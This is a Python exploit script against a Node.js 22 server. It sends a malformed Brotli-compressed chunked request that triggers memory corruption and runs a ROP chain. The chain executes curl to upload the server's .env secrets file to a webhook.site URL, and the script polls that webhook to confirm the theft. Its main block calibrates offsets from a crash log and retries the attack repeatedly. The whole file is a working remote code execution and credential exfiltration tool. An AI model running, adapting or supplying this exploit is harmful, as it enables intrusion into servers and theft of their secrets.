#!/usr/bin/env python3
import os,sys,struct,time,socket,re,json,urllib.request,subprocess
sys.path.insert(0,'/tmp/moonlab')
from node2shell_lab import malformed_brotli

HOST='127.0.0.1'; PORT=int(os.environ.get('PORT','3103')); PATH='/api/request'
PREFIX_SIZE=1031; SOURCE_OFF=0x3d7; PATH_OFF=0x277
OFF_ARG1=0x200; OFF_ARG2=0x180
INITIAL_POS=0x3d1ef7c0
# Node 22.23.3 x86-64 official
BSS=0x6b74fe0
POP_RAX=0xe81d9b; POP_RSI=0xf9522e; POP_RDX=0xeebde2; POP_RDI=0x1201233
SUB_RAX_RDX=0x1495d5d; STORE_RAX=0x10f2b1e; POP_R14=0x32d1abe
DUP2=0xe386e0; EXECVP_SITE=0x1d41eff
POP_RAX_ADJ=0x1416190; RET=0x1416197; PIVOT=0x228f8b8

def build_first(curl_path='/usr/bin/curl', envfile='/home/X-Wealth-Bakend/.env', url=None):
    prefix=bytearray(PREFIX_SIZE)
    if url is None: url='https://webhook.site/430995f4-02e8-46de-a03d-bc035bb54a09'
    p=curl_path.encode()+b'\0'; a1=('--data-binary=@'+envfile).encode()+b'\0'; a2=url.encode()+b'\0'
    assert PATH_OFF+len(p) <= PATH_OFF+0x30, 'path too long'
    assert OFF_ARG2+len(a2) <= OFF_ARG1, 'url too long'
    assert OFF_ARG1+len(a1) <= PATH_OFF, 'arg1 too long'
    prefix[PATH_OFF:PATH_OFF+len(p)]=p
    prefix[OFF_ARG1:OFF_ARG1+len(a1)]=a1
    prefix[OFF_ARG2:OFF_ARG2+len(a2)]=a2
    # rax starts at prefix[PATH_OFF] pointer
    chain=[
      POP_RSI, BSS+8, STORE_RAX,              # [BSS+8]=path
      POP_RSI, BSS+0x18, STORE_RAX,           # argv[0]=path
      POP_RDX, PATH_OFF-OFF_ARG1, SUB_RAX_RDX,  # rax=&arg1
      POP_RSI, BSS+0x20, STORE_RAX,           # argv[1]=arg1
      POP_RDX, OFF_ARG1-OFF_ARG2, SUB_RAX_RDX,  # rax=&arg2
      POP_RSI, BSS+0x28, STORE_RAX,           # argv[2]=arg2
      POP_RAX, 0, POP_RSI, BSS+0x30, STORE_RAX,# argv[3]=NULL
      POP_RAX, BSS+0x18, POP_RSI, BSS+0x10, STORE_RAX, # [BSS+0x10]=argv
      POP_R14, BSS, RET, EXECVP_SITE,
    ]
    chain_off=PATH_OFF+0x30
    assert chain_off+8*len(chain) <= SOURCE_OFF, (chain_off, len(chain))
    struct.pack_into('<'+'Q'*len(chain), prefix, chain_off, *chain)
    struct.pack_into('<QQ', prefix, SOURCE_OFF, POP_RAX_ADJ, PIVOT)
    return malformed_brotli(bytes(prefix),0xFFFFFF,0,184,10)+b'\0'*3

def stage2(pos):
    b=bytearray(256); b[7]=8
    struct.pack_into('<iII',b,15,pos,0x7fffffff,0x7fffffff)
    return bytes(b)

def chunk(d): return f'{len(d):x}\r\n'.encode()+d+b'\r\n'

def send_once(first, pos, host=None, port=None, path=None, read_timeout=1.0, delay=0.5):
    host=host or HOST; port=port or PORT; path=path or PATH
    s=socket.create_connection((host,port),10); s.settimeout(read_timeout)
    req=(f'POST {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUser-Agent: Mozilla/5.0\r\n'
         'Content-Type: application/json\r\nContent-Encoding: br\r\n'
         'Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n').encode()
    s.sendall(req+chunk(first)); time.sleep(delay)
    try: s.sendall(chunk(stage2(pos))+b'0\r\n\r\n')
    except OSError: pass
    data=b''
    try:
        while True:
            p=s.recv(4096)
            if not p: break
            data+=p
            if len(data)>200000: break
    except Exception: pass
    s.close(); return data

def wh_requests(uuid='430995f4-02e8-46de-a03d-bc035bb54a09'):
    try:
        d=json.load(urllib.request.urlopen(f'https://webhook.site/token/{uuid}/requests?sorting=newest',timeout=15))
        return d.get('data') or []
    except Exception as e:
        return []

def health(host=None,port=None):
    host=host or HOST; port=port or PORT
    try:
        r=urllib.request.urlopen(urllib.request.Request(f'http://{host}:{port}/',headers={'User-Agent':'Mozilla/5.0 Chrome/140'}),timeout=1.0)
        return r.status==200
    except Exception: return False

if __name__=='__main__':
    # local calibration test: send crash with 0x7fffffff, parse segv log, then try computed P
    log='/tmp/n2sgh/segv22.log'
    n0=len(wh_requests())
    print('wh baseline',n0,flush=True)
    first=build_first()
    for _ in range(50):
        if health(): break
        time.sleep(0.1)
    send_once(first, 0x7fffffff, read_timeout=0.5)
    time.sleep(0.7)
    txt=open(log,errors='replace').read()
    cr=txt.split('===CRASH===')[-1]
    m=re.search(r'rip=(0x[0-9a-f]+).*r8=(0x[0-9a-f]+).*rsp=(0x[0-9a-f]+).*rbp=(0x[0-9a-f]+)',cr)
    print('crash',m.group(0) if m else cr[:200],flush=True)
    if not m: sys.exit(1)
    rip=int(m.group(1),16); r8=int(m.group(2),16); rbp=int(m.group(4),16)
    saved=rbp+8
    P=(0x7fffffff + (saved - r8)) & 0xffffffff
    if P>=0x80000000: P-=0x100000000
    print('rip=%#x saved=%#x r8=%#x P=%#x signed=%d'%(rip,saved,r8,P & 0xffffffff,P),flush=True)
    ok=False
    for a in range(1,61):
        for _ in range(80):
            if health(): break
            time.sleep(0.08)
        try: send_once(first, P, read_timeout=0.3)
        except Exception as e: print('send err',repr(e),flush=True); time.sleep(0.2); continue
        time.sleep(0.25)
        reqs=wh_requests()
        new=reqs[:max(0,len(reqs)-n0)] if len(reqs)>=n0 else reqs
        # look for LOCAL_TEST in any recent request content
        for r in reqs[:5]:
            c=str(r.get('content',''))
            if 'LOCAL_TEST_123' in c:
                print('WEBHOOK HIT attempt',a, c[:200],flush=True); ok=True; break
        if ok: break
        if a%5==0: print('attempt',a,flush=True)
    print('DONE ok=',ok,flush=True)
